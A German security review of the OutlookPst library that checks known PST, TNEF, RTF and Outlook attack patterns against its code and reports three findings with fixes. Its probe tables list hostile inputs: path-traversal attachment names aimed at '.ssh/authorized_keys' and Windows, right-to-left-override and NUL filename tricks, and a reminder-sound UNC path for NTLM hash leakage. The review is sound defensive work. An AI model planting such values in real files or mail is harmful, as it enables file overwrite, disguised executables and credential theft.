# Abgleich mit bekannten Angriffsmustern – Dezember 2026

Stand: Commit `fc4ef79` (Branch `claude/sweet-planck-nn5sb7`, PR #9), nach den Fixes aus
[`security-review-2026-12.md`](security-review-2026-12.md).

## Fragestellung

Mit welchen Mustern waren Angreifer und Sicherheitsforscher bei anderen PST-Lesern, bei verwandten Formaten (TNEF,
Compressed RTF, MSG) und bei Outlook selbst erfolgreich, und greift eines davon bei OutlookPst?

## Vorgehen

1. **Recherche:** Ausgewertet wurden öffentliche CVEs und Advisories zu folgenden Bereichen (Quellen am Ende):
   - libpff (2018 und 2026)
   - ytnef und tnef (X41-2017-002, X41-2017-004)
   - Compressed RTF
   - MimeKit
   - Konverter, die Anhänge auf die Platte schreiben (Unstructured, eml_parser)
   - inhaltliche Outlook-Angriffe: CVE-2023-23397, Home Page (CVE-2017-11774), Regeln und Formulare (Ruler), MonikerLink, RTF-OLE
2. **Code:** Jedes Muster ist an der Stelle nachgesehen, an der OutlookPst dieselbe Struktur liest oder schreibt.
3. **Proben:** Wo der Code die Frage nicht klar beantwortet, liefen präparierte Eingaben gegen den aktuellen Stand. Die
   Proben liegen nicht im Repository.

Wichtig für die Einordnung: Die Konverter (`OutlookPst.Eml`, `OutlookPst.Pim`) wandeln EML, iCalendar und vCard
**in** PST um. Ein inhaltlicher Outlook-Angriff betrifft deshalb den Weg „präparierte EML/ICS → PST → Outlook des
Opfers“. Ebenso betrifft er Kopien und Änderungen bestehender PST-Dateien. Der Leser selbst stellt nur Werte bereit.

## Ergebnis in Kürze

- **Parser-Muster:** Keines der Muster, mit denen bei libpff, ytnef/tnef und beim Compressed RTF Fehler gefunden
  wurden, greift. Die betroffenen Strukturen werden gegen ihren Puffer geprüft. Wo Größen aus der Datei kommen, gelten
  die Grenzen aus der Sicherheitsprüfung. Die TNEF-Proben mit überlaufenden Längen und Zählern enden ohne Ausnahme und
  mit weniger als 80 KB Allokation.
- **Inhaltliche Outlook-Angriffe:** CVE-2023-23397, Home Page, Regeln/Formulare und Anhänge als Verweis lassen sich über
  die Konverter nicht in eine PST bringen. Eine **Kopie** übernimmt solche Inhalte aber unverändert, und der Report
  meldet sie nicht (K3).
- **Drei Befunde:**

| # | Befund | Schwere | Muster aus |
|---|---|---|---|
| K1 | Anhangnamen mit Pfadanteilen gehen unverändert in die PST und wieder heraus | **mittel** | ytnef X41-2017-002, Unstructured CVE-2025-64712, eml_parser CVE-2026-29780 |
| K2 | Richtungs- und Steuerzeichen (U+202E, NUL) in Anhangnamen bleiben erhalten | niedrig–mittel | MITRE ATT&CK T1036.002 (Right-to-Left Override) |
| K3 | Kopie und Report übergehen bekannte Outlook-Persistenz- und Leak-Indikatoren | niedrig (Empfehlung) | CVE-2023-23397, CVE-2017-11774, Ruler (T1137.003–.005) |

## Abgleich im Einzelnen

### Parser-Muster

| Muster | Quelle | Stelle in OutlookPst | Ergebnis |
|---|---|---|---|
| Offsets eines Mehrfachwerts unterlaufen, Lesen vor oder hinter dem Puffer | libpff CVE-2026-110598 | `PropertyValue.SplitVariable`: Zähler gegen Länge, Offsets steigend und innerhalb der Daten | nicht betroffen |
| Größe einer Spaltendefinition nicht gegen den Restpuffer geprüft | libpff CVE-2026-116736 | `TableInfo.Read`: Größe 1/2/4/8, Offset + Größe innerhalb der Zeile, Bit innerhalb der CEB. `ReadCell` prüft die Typgröße gegen die Zellbreite | nicht betroffen |
| Off-by-one beim Lesen von 0x6C-Tabellen | libpff CVE-2026-116735 | 0x6C-Tabellen werden nicht gelesen; ein Heap dieser Signatur führt zu `PstFormatException` | nicht betroffen |
| Heap-Überlesen in der Named-Property-Map | libpff CVE-2018-11723 | `NamedPropertyMap.ReadName` mit Grenzen und Überlappungsschutz (S2); Korpusfälle `name-map-*` | nicht betroffen |
| Schleifen und Rekursion in Knoten-, Subnode- und Ordnerbäumen | Fuzzing-Funde in libpff und java-libpst | Ring-, Tiefen- und Doppelt-Prüfungen; Korpusfälle `*-points-to-itself`, `folders-in-a-ring`, `folder-lists-itself` | nicht betroffen |
| Allokation nach einer Größe oder Zahl aus der Datei | allgemein; S3 | `MaxValueLength`; Listen wachsen beim Lesen; Korpusfall `table-rows-in-blocks-the-file-lacks` | nicht betroffen |
| Compressed RTF liest über seine Eingabe hinaus | ytnef CVE-2017-6802, CVE-2017-9474 | `CompressedRtf.Decompress`: Header, COMPSIZE gegen die Datenlänge, RAWSIZE gegen das Limit und `Array.MaxLength` (Review 2.3) | nicht betroffen |
| zlib-Blöcke (4K-OST) als Dekompressionsbombe | allgemein | `NdbReader.Inflate`: höchstens die Größe aus dem BBT-Eintrag, mehr ist Schaden | nicht betroffen |
| TNEF: Attributlänge 0xFFFFFFF0, Ganzzahlüberlauf bei der Allokation | tnef CVE-2017-6308 | Probe T3: MimeKit lehnt ab, der Mapper behält `winmail.dat` als Datei, 60 KB Allokation | nicht betroffen |
| TNEF: 0x7FFFFFFF Eigenschaften oder Werte, Wertlänge 0x7FFFFFF0 | ytnef X41-2017-002 (CVE-2017-6298 ff.) | Proben T1, T2, T2b–T2d: ebenso, unter 63 KB, unter 3 ms | nicht betroffen |
| TNEF in TNEF ohne Ende | ytnef, S10/S16 | Budget `MaxTnefBytes` und Tiefe `MaxAttachedMessageDepth` | nicht betroffen |
| Compressed RTF in TNEF als Verstärker | allgemein | Probe T7: 11,5 MB Mail, deren RTF-Body 67 MB behauptet, kostet 54 MB Allokation. Der RTF-Body wird verworfen, weil die Mail einen eigenen Body hat | nicht betroffen (begrenzt) |
| CRLF-Injection beim Erzeugen von MIME | MimeKit CVE-2026-30227 (behoben in 4.15.1) | MimeKit 5.0.0, also nach 4.15.1; OutlookPst erzeugt kein MIME | nicht betroffen |
| DoS beim Prüfen von S/MIME | MimeKit GHSA-gmc6-fwg3-75m5 (behoben in 4.7.1) | MimeKit 5.0.0, `System.Security.Cryptography.Pkcs` 10.0.15; S/MIME wird nicht geprüft | nicht betroffen |
| Absturz eines Scanners an einer PST | F-Secure CVE-2021-40836 | Allgemeine DoS-Klasse. Abgedeckt durch die Grenzen, die Prüfung auf unerwartete Ausnahmen im Korpus und den Fuzzer | nicht betroffen |

### Inhaltliche Outlook-Angriffe

| Muster | Quelle | Import (EML/ICS/VCF → PST) | Kopie / Änderung | Report |
|---|---|---|---|---|
| Erinnerungston auf einer UNC-Freigabe (`PidLidReminderFileParameter`): NTLM-Hash an den Angreifer | CVE-2023-23397, aktiv ausgenutzt (Forest Blizzard) | nicht möglich: `VALARM`/`ATTACH` wird nicht übernommen, TNEF-Eigenschaften werden nicht durchgereicht (Probe T6) | unverändert übernommen (Probe D) | keine Meldung (K3) |
| Home Page eines Ordners (`PR_FOLDER_WEBVIEWINFO`, 0x36DF): Code beim Öffnen des Ordners | CVE-2017-11774, Ruler, OilRig/APT34 | nicht möglich: `FolderItem` hat keine solche Eigenschaft | Ordnerknoten werden 1:1 kopiert | keine Meldung (K3) |
| Client-Regeln, die ein Programm starten, und eigene Formulare mit Skript (FAI-Nachrichten) | Ruler; MITRE T1137.003, T1137.005 | nicht möglich: Konverter schreiben keine FAI-Nachrichten | FAI immer mit kopiert; `LeaveOut` kann sie nicht nennen | keine Meldung (K3) |
| Anhang als Verweis auf UNC-Pfad oder URL (`PidTagAttachMethod` 2/3/4) | NTLM-Leak-Muster | nicht möglich: der Writer schreibt nur „by value“ und eingebettete Nachrichten; aus einem Verweis in TNEF wird kein Verweis-Anhang, die `winmail.dat` bleibt als Datei (Probe T5) | unverändert übernommen | keine Meldung (K3) |
| `file://`-Link mit `!` im HTML-Body (MonikerLink) und RTF-Body mit OLE-Verweis auf eine Freigabe | CVE-2024-21413, CVE-2018-0950 | HTML geht unverändert durch, wie bei normaler Zustellung; die Konverter schreiben keinen RTF-Body | unverändert | – |
| Pfad in Anhangnamen beim Speichern | ytnef X41-2017-002, Unstructured CVE-2025-64712, eml_parser CVE-2026-29780 | Name unverändert übernommen | unverändert | – (**K1**) |
| Anhangname mit U+202E oder NUL | T1036.002 | unverändert übernommen | unverändert | – (**K2**) |
| Abruf von URLs aus vCard-`PHOTO` oder iCal-`ATTACH` (SSRF) | allgemein | kein HTTP-Client im Code | – | – |
| PST-Passwort als Schutz | bekannt: nur CRC32 im Store | – | – | Report sagt „protects nothing“ |

Ein allgemeiner Hinweis: Ein Import über PST umgeht die Prüfungen eines Mail-Gateways, etwa Virenscanner,
Link-Umschreibung und Anhangfilter. Wer fremde EML-Dateien in eine PST packt, sollte die Inhalte vorher so prüfen
lassen, als kämen sie per Mail.

## Befunde

### K1 Anhangnamen mit Pfadanteilen gehen unverändert in die PST und wieder heraus

- **Ort:**
  - `src/OutlookPst.Eml/EmlMapper.cs` `NameOf` übernimmt `part.FileName ?? part.ContentType.Name`.
  - Die Anhänge aus TNEF übernehmen ihren Titel.
  - `StoreWriter` schreibt den Namen in `PidTagAttachLongFilename`, `PidTagAttachFilename` und `PidTagDisplayName`.
  - `PstAttachment.FileName` liefert ihn beim Lesen roh zurück. Die Dokumentation weist nicht darauf hin, dass er aus
    der Datei kommt.
- **Gemessen:**

  | Probe | Eingabe | Name in der PST |
  |---|---|---|
  | M1 | `filename="../../../.ssh/authorized_keys"` | `../../../.ssh/authorized_keys` |
  | M3 | `filename*=UTF-8''..%2F..%2Fevil.sh` (RFC 2231) | `../../evil.sh` |
  | T4 | TNEF-Titel `..\..\..\Windows\x.exe` | `..\..\..\Windows\x.exe` |

  Bei M2 (`C:\Users\…`) entfernt nur die Quoting-Regel von MIME die Backslashes. Das ist Zufall, kein Schutz.
- **Folge:** OutlookPst schreibt selbst keine Anhänge auf die Platte. Wer aber Anhänge unter `FileName` speichert, der
  häufigste Anwendungsfall eines Exporters, schreibt außerhalb des Zielordners. Das gilt für jede Anwendung, die mit
  OutlookPst liest, und für jedes Werkzeug, das die erzeugte PST später liest. Genau dieses Muster war bei ytnef, bei
  Unstructured (bis CVSS 9,8) und bei eml_parser erfolgreich. Laut MS-OXPROPS hält `PidTagAttachLongFilename` Dateiname
  und Endung; der Pfad gehört in `PidTagAttachLongPathname`.
- **Fix:**
  - Im Konverter den Namen auf den letzten Pfadteil kürzen (`/`, `\`, `:`). Leere Namen, `.` und `..` ersetzen.
  - Im Writer, oder für den Leser als Hilfe (`PstAttachment.SafeFileName` o. Ä.), dieselbe Regel anbieten.
  - `FileName` als Wert aus der Datei dokumentieren, der vor dem Speichern bereinigt werden muss.
  - Der Korpus hat dafür schon `hostile/names`.

### K2 Richtungs- und Steuerzeichen in Anhangnamen bleiben erhalten

- **Ort:** wie K1.
- **Gemessen:**
  - M4: `Rechnung\u202Efdp.exe` wird als „Rechnungexe.pdf“ angezeigt.
  - M5: `report.pdf\u0000.exe`. Ein Leser, der am NUL abschneidet, zeigt „report.pdf“. Die gespeicherte Datei endet auf
    „.exe“, oder ihr Speichern scheitert.
- **Folge:** Right-to-Left Override ist eine seit Jahren benutzte Tarnung für ausführbare Anhänge (T1036.002). Der
  NUL-Trick setzt darauf, dass Leser denselben Namen verschieden lesen. Der Report maskiert diese Zeichen in seiner
  eigenen Ausgabe schon (S7), der Konverter nicht.
- **Fix:** Im Konverter NUL und andere Steuerzeichen entfernen. Bidi-Steuerzeichen (U+202A–U+202E, U+2066–U+2069,
  U+200E/F, U+061C) entfernen oder sichtbar ersetzen, wie der Report es tut.

### K3 Kopie und Report übergehen bekannte Outlook-Persistenz- und Leak-Indikatoren

- **Ort:**
  - `PstReport` prüft Struktur und Konsistenz, aber keine Inhalte.
  - `StoreWriter.Copy` kopiert Ordnerknoten und FAI-Nachrichten 1:1.
  - `PstCopyOptions.LeaveOut` kann FAI-Nachrichten nicht nennen.
- **Gemessen (Probe D):** Ein Termin mit `PidLidReminderFileParameter = \\203.0.113.7\share\ding.wav`,
  `PidLidReminderOverride = true` und `PidLidReminderPlaySound = true`:
  - Der Report sagt `Consistent`, ohne Befund.
  - Die Kopie enthält alle drei Eigenschaften unverändert.
- **Folge:** Das ist keine Lücke in OutlookPst. Eine Kopie soll treu sein, und Outlooks eigener Import verhält sich
  genauso. Wer OutlookPst aber zum Prüfen oder Bereinigen von Postfächern einsetzt, etwa bei einer Migration oder in der
  Forensik, bekommt keinen Hinweis auf genau die Inhalte, nach denen etwa Microsofts eigenes Prüfskript zu CVE-2023-23397
  sucht. Bösartige Regeln und Formulare in FAI-Nachrichten lassen sich beim Kopieren nicht weglassen.
- **Vorschlag:**
  - Eine Befundgruppe „Inhalt“ im Report (Schwere Warning), auf Wunsch ein- oder abschaltbar:
    - Erinnerungston mit UNC-Pfad oder URL
    - Ordner mit Home Page (0x36DF gesetzt)
    - FAI-Nachrichten der Klassen `IPM.Rule.Version2.Message`, `IPM.ExtendedRule.Message` und eigener Formulare
    - Anhänge als Verweis mit UNC-Pfad oder URL
    - Anhangnamen mit Pfadanteilen, Steuer- oder Bidi-Zeichen
  - Für die Kopie eine Option, FAI-Nachrichten einer Klasse oder die Home-Page-Eigenschaft wegzulassen.

## Was nicht geprüft wurde

- **libpff-Details:** Die beiden HackMD-Write-ups zu den libpff-Fehlern von 2026 sind nicht mehr erreichbar (404). Die
  Zuordnung beruht auf den Kurzbeschreibungen der Advisories: Funktionsname, betroffenes Feld, Fehlerart.
- **Outlooks Darstellung:** Wie Outlook HTML und RTF darstellt, liegt außerhalb der Bibliothek.
- **Fuzzing:** Ein langer Fuzzing-Lauf wurde nicht wiederholt. Der Harness unter `tests/OutlookPst.Fuzz` deckt den Leser
  ab, aber nicht die Konverter.
- **MimeKit:** Die TNEF- und MIME-Verarbeitung von MimeKit ist nur von außen geprüft (Black-Box).

## Quellen

- libpff: [CVE-2026-110598](https://www.mend.io/vulnerability-database/CVE-2026-110598/),
  [CVE-2026-116736](https://www.vulncheck.com/advisories/libpff-through-20260926-heap-out-of-bounds-read-via-libpff-table-read-values-array),
  [CVE-2026-116735](https://www.vulncheck.com/advisories/libpff-through-20260926-heap-out-of-bounds-read-via-libpff-table-read-6c-record-entries),
  [CVE-2018-11723](https://nvd.nist.gov/vuln/detail/CVE-2018-11723)
- TNEF: [X41-2017-002 ytnef](https://x41-dsec.de/lab/advisories/x41-2017-002-ytnef),
  [X41-2017-004 tnef](https://www.x41-dsec.de/lab/advisories/x41-2017-004-tnef/),
  [CVE-2017-6308](https://nvd.nist.gov/vuln/detail/CVE-2017-6308)
- Compressed RTF: [CVE-2017-6802](https://osv.dev/vulnerability/CVE-2017-6802),
  [CVE-2017-9474](https://www.rapid7.com/db/vulnerabilities/cve-2017-9474/)
- MimeKit: [GHSA-gmc6-fwg3-75m5](https://osv.dev/vulnerability/GHSA-gmc6-fwg3-75m5),
  [CVE-2026-30227](https://nvd.nist.gov/vuln/detail/CVE-2026-30227)
- Anhangnamen: [CVE-2025-64712 (Unstructured)](https://nvd.nist.gov/vuln/detail/CVE-2025-64712),
  [CVE-2026-29780 (eml_parser)](https://nvd.nist.gov/vuln/detail/CVE-2026-29780)
- Outlook-Inhalte:
  - [Microsoft zu CVE-2023-23397](https://microsoft.com/en-us/security/blog/2023/03/24/guidance-for-investigating-attacks-using-cve-2023-23397/)
  - [Unit 42 zu CVE-2023-23397](https://unit42.paloaltonetworks.com/threat-brief-cve-2023-23397/)
  - [Akamai zum Patch-Bypass](https://akamai.com/blog/security-research/important-outlook-vulnerability-bypass-windows-api)
  - [SensePost: Home Page](https://sensepost.com/blog/2017/outlook-home-page-another-ruler-vector/)
  - [Mandiant zu CVE-2017-11774](https://cloud.google.com/blog/topics/threat-intelligence/breaking-the-rules-tough-outlook-for-home-page-attacks/)
  - [MITRE T1137.004](https://attack.mitre.org/techniques/T1137/004)
- Outlook-Darstellung: [CVE-2024-21413 (MonikerLink)](https://nvd.nist.gov/vuln/detail/CVE-2024-21413),
  [CVE-2018-0950 (RTF/OLE)](https://nvd.nist.gov/vuln/detail/CVE-2018-0950)
- Scanner: [CVE-2021-40836](https://nvd.nist.gov/vuln/detail/CVE-2021-40836)
